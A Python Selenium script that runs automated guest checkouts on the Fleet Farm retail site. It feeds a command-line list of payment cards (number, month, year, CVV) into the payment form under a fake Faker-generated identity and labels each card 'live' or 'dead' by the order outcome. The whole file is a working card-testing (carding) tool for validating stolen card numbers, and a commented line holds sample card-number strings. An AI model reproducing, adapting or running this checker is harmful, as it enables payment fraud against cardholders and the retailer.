import selenium
import random 
import string
import time
from selenium import webdriver
from selenium.webdriver.common import keys
from selenium.webdriver.common.action_chains import ActionChains
from selenium.webdriver import ActionChains
from selenium.webdriver.support.select import Select
from selenium.webdriver.common.keys import Keys
from selenium.common.exceptions import NoSuchElementException
from random import seed
from faker import Faker
from random import randint
from time import sleep
from captche import estadocc
from captche import updatecc
import sys, json, time

global data
num=0
cont=0

fake = Faker(['en-US', 'en_US', 'en_US', 'en-US'])
first_name=fake.first_name()
last_name=fake.last_name()
city=fake.city()
street_address=fake.street_address()
state=fake.state()
zipcode=fake.zipcode()
phone_number=fake.phone_number()
correo=fake.email()

def iselementpresent_css(driver,by):
    try:
        sleep(1)
        driver.find_element_by_css_selector(by);
        return True
    except NoSuchElementException:
        return False

def iselementpresent_id(driver,by):
    try:
        sleep(1)
        driver.find_element_by_id(by)
        return True
    except NoSuchElementException:
        return False

def elementdisplayed(driver,elemet):
    if driver.find_element_by_xpath(elemet).is_displayed():
        return True
    else:
        return False
def elementdisplayed_css(driver,elemet):
    if driver.find_element_by_css_selector(elemet).is_displayed():
        return True
    else:
        return False

def click_xpath(driver,elemet):
    driver.find_element_by_xpath(elemet).click()
def click_id(driver,elemet):
    driver.find_element_by_id(elemet).click()
def click_name(driver,elemet):
    driver.find_element_by_name(elemet).click()

def submit_xpath(driver,elemet):
    driver.find_element_by_xpath(elemet).submit()

def send_keys_xpath(driver,elemt,keys):
    driver.find_element_by_xpath(elemt).send_keys(keys)

def send_keys_name(driver,elemt,keys):
    driver.find_element_by_name(elemt).send_keys(keys)

def send_keys_ccs(driver,elemt,keys):
    driver.find_element_by_css_selector(elemt).send_keys(keys)

def send_keys_id(driver,elemt,keys):
    driver.find_element_by_id(elemt).send_keys(keys)

def get_random_string(length):
    letters = string.ascii_lowercase
    result_str = ''.join(random.choice(letters) for i in range(length))
    return result_str

def randomnumber(inicio,fin):
    
    for _ in range(fin):
        value = randint(inicio, fin)
        return value

def iselementpresent(driver,by):
    try:
        sleep(1)
        driver.find_element_by_xpath(by)
        return True
    except NoSuchElementException:
        return False

def iselementpresent_name(driver,by):
    try:
        sleep(1)
        driver.find_element_by_name(by)
        return True
    except NoSuchElementException:
        return False


def tiempoelemento(driver,by):
    elemento=""
    tiempo=0
    while elemento=="":
        if tiempo<=30:
            if iselementpresent(driver,by):
                if driver.find_element_by_xpath(by).is_displayed():
                    elemento="ok"
        else:
            elemento="Error"
        tiempo=tiempo+1
    
    if elemento!="Error":
        return True
    else:
        return False

def tiempoelemento_name(driver,by):
    elemento=""
    tiempo=0
    while elemento=="":
        if tiempo<=30:
            if iselementpresent_name(driver,by):
                if driver.find_element_by_name(by).is_displayed():
                    elemento="ok"
        else:
            elemento="Error"
        tiempo=tiempo+1
    
    if elemento!="Error":
        return True
    else:
        return False

def tiempoelemento_css(driver,by):
    elemento=""
    tiempo=0
    while elemento=="":
        if tiempo<=30:
            if iselementpresent_css(driver,by):
                if driver.find_element_by_css_selector(by).is_displayed():
                    elemento="ok"
        else:
            elemento="Error"
        tiempo=tiempo+1
    
    if elemento!="Error":
        return True
    else:
        return False


def tiempoelemento_id(driver,by):
    elemento=""
    tiempo=0
    while elemento=="":
        if tiempo<=30:
            if iselementpresent_id(driver,by):
                if driver.find_element_by_id(by).is_displayed():
                    elemento="ok"
        else:
            elemento="Error"
        tiempo=tiempo+1
    
    if elemento!="Error":
        return True
    else:
        return False

def restart(driver):
     global cont
     global num
     cont=0
     driver.close()
     driver.quit()
     sleep(1)
     load()

def sum():
    global num
    global cont
    num+=1
    cont+=1

    

def load():
    print(data[num])

    contcc=0
    while contcc==0:

        resp=estadocc(data[num])
        print(resp)
        if(resp==False):
            sumNum()
        else:
            contcc=1

    if num>=len(data):
        sys.exit(1)

    options = webdriver.ChromeOptions()
    options.add_argument("--window-size=1920,1080")
    options.add_argument("--blink-settings=imagesEnabled=false")
    options.add_argument("--incognito")
    options.set_headless()
    driver = webdriver.Chrome(options=options)
    driver.get("https://www.fleetfarm.com/category/pets-wild-bird/pet-lovers-accessories/_/N-2347514962#/category/pets-wild-bird/pet-lovers-accessories/_/N-2347514962?null&Ns=sku.activePrice|0&_=1604088799734&Nrpp=48")
    sleep(1)
   
    clave=get_random_string(10)

    try:
        if(iselementpresent_id(driver,"main-iframe")):
            driver.switch_to_frame("main-iframe")
            sleep(0.5)
            if(iselementpresent(driver,"/html/body/div/div/div/div[1]/div[2]/div[1]/h2")):
                restart(driver)
        
        if(iselementpresent_id(driver,"ltkpopup-content")):
            driver.execute_script("document.querySelector('#ltkpopup-close-button > a').click();")
            sleep(0.3)
                  
        if(iselementpresent(driver,"/html/body/div[2]/div/div[1]/section[2]/div[2]/div[4]/ul/li[1]/div/div[1]/a")):
            producto="/html/body/div[3]/div/div[1]/section[2]/div[2]/div[4]/ul/li[" + str(randomnumber(1, 48)) + "]/div/div[1]/a"

        if(iselementpresent(driver,"/html/body/div[2]/div/div[1]/section[2]/div[2]/div[4]/ul/li[1]/div/div[1]/a")):

            producto="/html/body/div[2]/div/div[1]/section[2]/div[2]/div[4]/ul/li[" + str(randomnumber(1, 48)) + "]/div/div[1]/a"

        #producto="/html/body/div[3]/div/div[1]/section[2]/div[2]/div[4]/ul/li[" + str(randomnumber(1, 48)) + "]/div/div[1]/a"

        if(tiempoelemento(driver,producto)):
            pro=driver.find_element_by_xpath(producto).get_attribute("href")
            driver.get(pro)
            sleep(0.5)
            if(iselementpresent_id(driver,"product-size-in-inches")):
                sel=Select(driver.find_element_by_id("product-size-in-inches"))
                sel.select_by_index(1)
                sleep(2)
            if(iselementpresent_id(driver,"product-size")):
                sel2=Select(driver.find_element_by_id("product-size"))
                sel2.select_by_index(1)
                sleep(2)
            if(tiempoelemento(driver,"//*[@id='add-to-cart-form']/div[3]/a")):
                click_xpath(driver,"//*[@id='add-to-cart-form']/div[3]/a")
                sleep(2)
                if(iselementpresent(driver,"//*[@id='bopis-modal']/div[2]/div[1]/div/div/div[1]/h2")):
                    if(elementdisplayed(driver,"//*[@id='bopis-modal']/div[2]/div[1]/div/div/div[1]/h2")):
                        load2(driver)
                
                driver.get("https://www.fleetfarm.com/checkout/cart.jsp")
                sleep(2)
                driver.execute_script("document.querySelector('#moveToPurchaseInfo').click();")
                sleep(2)
                if(tiempoelemento(driver,"//*[@id='guest-checkout-form']/div/a")):
                    click_xpath(driver,"//*[@id='guest-checkout-form']/div/a")
                    sleep(2)
                    if(tiempoelemento_name(driver,"firstName")):
                        send_keys_name(driver,"firstName",first_name)
                        send_keys_name(driver,"lastName",last_name)
                        send_keys_name(driver,"address1",street_address)
                        send_keys_name(driver,"city","NEW YORK")
                        Select(driver.find_element_by_name("state")).select_by_value("NY")
                        send_keys_name(driver,"zip","10001")
                        send_keys_name(driver,"phoneNumber",phone_number)
                        sleep(2)
                        click_name(driver,"address-submit")
                        sleep(1)
                        if(iselementpresent(driver,"//*[@id='avsModal']/div[2]/div[1]/div/div/div[2]/ul/li[2]/div/div[3]/a")):
                            click_xpath(driver,"//*[@id='avsModal']/div[2]/div[1]/div/div/div[2]/ul/li[2]/div/div[3]/a")
                        sleep(0.5)
                        if(tiempoelemento_name(driver,"method-submit")):
                            click_name(driver,"method-submit")
                            sleep(1)
                            if(tiempoelemento_name(driver,"card-type")):
                                pagar(driver)
                            else:
                                restart(driver)
                        else:
                            restart(driver)
                    else:
                        restart(driver)
                else:
                    restart(driver)
            else:
                restart(driver)
        else:
            restart(driver)

    except Exception as ex:
        print(str(ex))
        restart(driver)

def load2(driver):
    print(data[num])

    contcc=0
    while contcc==0:

        resp=estadocc(data[num])
        print(resp)
        if(resp==False):
            sumNum()
        else:
            contcc=1

    if num>=len(data):
        sys.exit(1)


    
    driver.get("https://www.fleetfarm.com/category/pets-wild-bird/pet-lovers-accessories/_/N-2347514962#/category/pets-wild-bird/pet-lovers-accessories/_/N-2347514962?null&Ns=sku.activePrice|0&_=1604088799734&Nrpp=48")
    sleep(1)
   
    clave=get_random_string(10)

    try:
        if(iselementpresent_id(driver,"main-iframe")):
            driver.switch_to_frame("main-iframe")
            sleep(0.5)
            if(iselementpresent(driver,"/html/body/div/div/div/div[1]/div[2]/div[1]/h2")):
                restart(driver)
        
        if(iselementpresent_id(driver,"ltkpopup-content")):
            driver.execute_script("document.querySelector('#ltkpopup-close-button > a').click();")
            sleep(0.3)
        
        producto="/html/body/div[3]/div/div[1]/section[2]/div[2]/div[4]/ul/li[" + str(randomnumber(1, 48)) + "]/div/div[1]/a"

        if(tiempoelemento(driver,producto)):
            pro=driver.find_element_by_xpath(producto).get_attribute("href")
            driver.get(pro)
            sleep(0.5)
            if(iselementpresent_id(driver,"product-size-in-inches")):
                sel=Select(driver.find_element_by_id("product-size-in-inches"))
                sel.select_by_index(1)
                sleep(2)
            if(iselementpresent_id(driver,"product-size")):
                sel2=Select(driver.find_element_by_id("product-size"))
                sel2.select_by_index(1)
                sleep(2)
            if(tiempoelemento(driver,"//*[@id='add-to-cart-form']/div[3]/a")):
                click_xpath(driver,"//*[@id='add-to-cart-form']/div[3]/a")
                sleep(2)
                if(iselementpresent(driver,"//*[@id='bopis-modal']/div[2]/div[1]/div/div/div[1]/h2")):
                    if(elementdisplayed(driver,"//*[@id='bopis-modal']/div[2]/div[1]/div/div/div[1]/h2")):
                        load2(driver)
                
                driver.get("https://www.fleetfarm.com/checkout/cart.jsp")
                sleep(2)
                driver.execute_script("document.querySelector('#moveToPurchaseInfo').click();")
                sleep(2)
                if(tiempoelemento(driver,"//*[@id='guest-checkout-form']/div/a")):
                    click_xpath(driver,"//*[@id='guest-checkout-form']/div/a")
                    sleep(2)
                    if(tiempoelemento_name(driver,"firstName")):
                        send_keys_name(driver,"firstName",first_name)
                        send_keys_name(driver,"lastName",last_name)
                        send_keys_name(driver,"address1",street_address)
                        send_keys_name(driver,"city","NEW YORK")
                        Select(driver.find_element_by_name("state")).select_by_value("NY")
                        send_keys_name(driver,"zip","10001")
                        send_keys_name(driver,"phoneNumber",phone_number)
                        sleep(2)
                        click_name(driver,"address-submit")
                        sleep(1)
                        if(iselementpresent(driver,"//*[@id='avsModal']/div[2]/div[1]/div/div/div[2]/ul/li[2]/div/div[3]/a")):
                            click_xpath(driver,"//*[@id='avsModal']/div[2]/div[1]/div/div/div[2]/ul/li[2]/div/div[3]/a")
                        sleep(0.5)
                        if(tiempoelemento_name(driver,"method-submit")):
                            click_name(driver,"method-submit")
                            sleep(1)
                            if(tiempoelemento_name(driver,"card-type")):
                                pagar(driver)
                            else:
                                restart(driver)
                        else:
                            restart(driver)
                    else:
                        restart(driver)
                else:
                    restart(driver)
            else:
                restart(driver)
        else:
            restart(driver)

    except Exception as ex:
        print(str(ex))
        restart(driver)



def sumNum():
    global num
    num+=1

def pagar(driver):

    try:

        print(data[num])
        contcc=0
        while contcc==0:

            resp=estadocc(data[num])
            if(resp==False):
                sumNum()
            else:
                contcc=1
        if(num>=len(data)):
            sys.exit(1)
        if num<len(data):

            if cont<20:
                datos = data[num].split('|')
                cc=datos[0]
                mes=datos[1]
                anio=datos[2]
                ccv=datos[3]
                sleep(1)
                typecard=""

                if str(cc[0])=="4":
                    typecard="visa"
                if str(cc[0])=="5":
                    typecard="masterCard"
                if str(cc[0])=="6":
                    typecard="discover"
                if str(cc[0])=="3":
                    typecard="americanExpress"

                Select(driver.find_element_by_name("card-type")).select_by_value(typecard)
                sleep(0.5)
                send_keys_name(driver,"card-number",cc)
                sleep(0.5)
                if cont==0:
                    send_keys_name(driver,"name",first_name+ " "+last_name)
                    sleep(0.3)
                Select(driver.find_element_by_name("month")).select_by_value(mes)
                sleep(0.3)
                Select(driver.find_element_by_name("year")).select_by_value(anio)
                sleep(0.3)

                if(cont==0):

                    if(len(ccv.lstrip())==3):
                        send_keys_name(driver,"cvv","000")
                    if(len(ccv.lstrip())==4):
                        send_keys_name(driver,"cvv","0000")
                else:
                    if(len(ccv.lstrip())==3):

                        send_keys_name(driver,"cvv","000"+Keys.ENTER)
                    if(len(ccv.lstrip())==4):

                        send_keys_name(driver,"cvv","0000"+Keys.ENTER)

                sleep(0.5)
                if(cont==0):
                    send_keys_name(driver,"email",correo+Keys.ENTER)
                    sleep(1)
                sleep(0.5)

                if(tiempoelemento_id(driver,"commit-order")):
                    click_id(driver,"commit-order")
                    sleep(0.5)
                else:
                        restart(driver)


                sleep(2)

                if confirmar(driver):
                    updatecc(data[num],"live")
                    print("live "+str(data[num]))
                    sum()
                    restart(driver)
                else:
                    updatecc(data[num],"dead")
                    print("dead "+str(data[num]))
                    sum()
                    pagar(driver)
                    
            else:
                restart(driver)
        else:
            sys.exit(1)

    except Exception as ex:
        print(str(ex))
        restart(driver)


def confirmar(driver):

    estado = ""
    resp = False
    tiempo = 0
    while estado=="":
        if tiempo<30:
            if iselementpresent(driver,"//*[@id='submitOrderForm']/div[1]/p"):
                if elementdisplayed(driver,"//*[@id='submitOrderForm']/div[1]/p"):
                    if driver.find_element_by_xpath("//*[@id='submitOrderForm']/div[1]/p").text != "" :
                        estado = "dead"

            if iselementpresent(driver,"/html/body/div[3]/div/div[1]/section[1]/div[1]/h1"):
                if elementdisplayed(driver,"/html/body/div[3]/div/div[1]/section[1]/div[1]/h1"):
                    if driver.find_element_by_xpath("/html/body/div[3]/div/div[1]/section[1]/div[1]/h1").text != "" :
                        estado = "live"    
        else:
            estado = "error"
        tiempo=tiempo+1

    if estado=="dead":

        click_xpath(driver,"//*[@id='submitOrderForm']/div[2]/a")
        sleep(0.5)
        if(tiempoelemento_name(driver,"method-submit")):
            click_name(driver,"method-submit")
            sleep(1)
            if(tiempoelemento_name(driver,"card-type")):
                driver.find_element_by_name("card-number").clear()
                sleep(0.5)
                driver.find_element_by_name("cvv").clear()
                sleep(0.5)
            else:
                restart(driver)
        else:
            restart(driver)
        
        sleep(1)
        return False
        
    if estado=="live":
        return True

    if estado=="error":
        restart(driver)
        return False



try:
    data = (sys.argv[1])
    #data="[ 5103080000622156|04|2023|868 , 5154515271946428|08|2022|350 , 5154515271944118|08|2022|885 ]"
   

except:
    print ('ERROR')
    sys.exit(1)
data= (data.replace("[",""))
data= (data.replace("]",""))
data= (data.replace(" ",""))

data=data.split(",")


load()









